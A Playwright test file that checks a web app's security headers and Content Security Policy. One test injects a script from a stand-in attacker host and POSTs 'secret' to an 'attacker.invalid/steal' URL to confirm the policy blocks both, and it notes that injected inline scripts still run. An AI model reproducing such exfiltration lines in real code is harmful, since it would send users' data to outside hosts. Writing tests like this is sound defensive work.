import { expect, test } from "@playwright/test";

test.describe("security headers", () => {
  test("come with pages and API answers alike", async ({ request }) => {
    for (const path of ["/login", "/api/mobile/streets"]) {
      const headers = (await request.get(path)).headers();

      expect(headers["x-content-type-options"], path).toBe("nosniff");
      expect(headers["x-frame-options"], path).toBe("DENY");
      expect(headers["strict-transport-security"], path).toContain("max-age=");
      expect(headers["referrer-policy"], path).toBe("strict-origin-when-cross-origin");
      expect(headers["permissions-policy"], path).toContain("camera=()");
      expect(headers["content-security-policy"], path).toContain("frame-ancestors 'none'");
    }
  });

  // The policy refuses for real: a page that reports a violation is a page with something broken.
  for (const path of ["/", "/login"]) {
    test(`the content security policy refuses nothing on ${path}`, async ({ page }) => {
      const violations: string[] = [];
      page.on("console", (message) => {
        if (message.text().includes("Content Security Policy")) violations.push(message.text());
      });

      await page.goto(path);
      await page.waitForLoadState("networkidle");

      expect(violations).toEqual([]);
    });
  }

  // The browser's own verdict on what the policy would refuse, and on what it would not.
  test("the policy refuses foreign code and data leaving the site, but not an inline script", async ({ page }) => {
    await page.goto("/privacy");

    const verdict = await page.evaluate(async () => {
      const refused: string[] = [];
      document.addEventListener("securitypolicyviolation", (event) => refused.push(event.effectiveDirective));

      const foreign = document.createElement("script");
      foreign.src = "https://attacker.invalid/payload.js";
      document.head.append(foreign);
      await fetch("https://attacker.invalid/steal", { method: "POST", body: "secret" }).catch(() => {});

      const inline = document.createElement("script");
      inline.textContent = "window.inlineScriptRan = true";
      document.head.append(inline);

      await new Promise((resolve) => setTimeout(resolve, 300));
      return { refused, inlineScriptRan: (window as { inlineScriptRan?: boolean }).inlineScriptRan === true };
    });

    expect(verdict.refused).toContain("script-src-elem");
    expect(verdict.refused).toContain("connect-src");
    // Known limit, kept visible: Next needs inline scripts, so an injected one is not stopped.
    expect(verdict.inlineScriptRan).toBe(true);
  });

  test("the report collector takes a browser's report and anything else without complaint", async ({ request }) => {
    const report = {
      "csp-report": { "document-uri": "http://localhost:3100/login", "blocked-uri": "https://x.invalid" },
    };

    expect((await request.post("/api/csp-report", { data: report })).status()).toBe(204);
    expect((await request.post("/api/csp-report", { data: "not json at all" })).status()).toBe(204);
  });
});
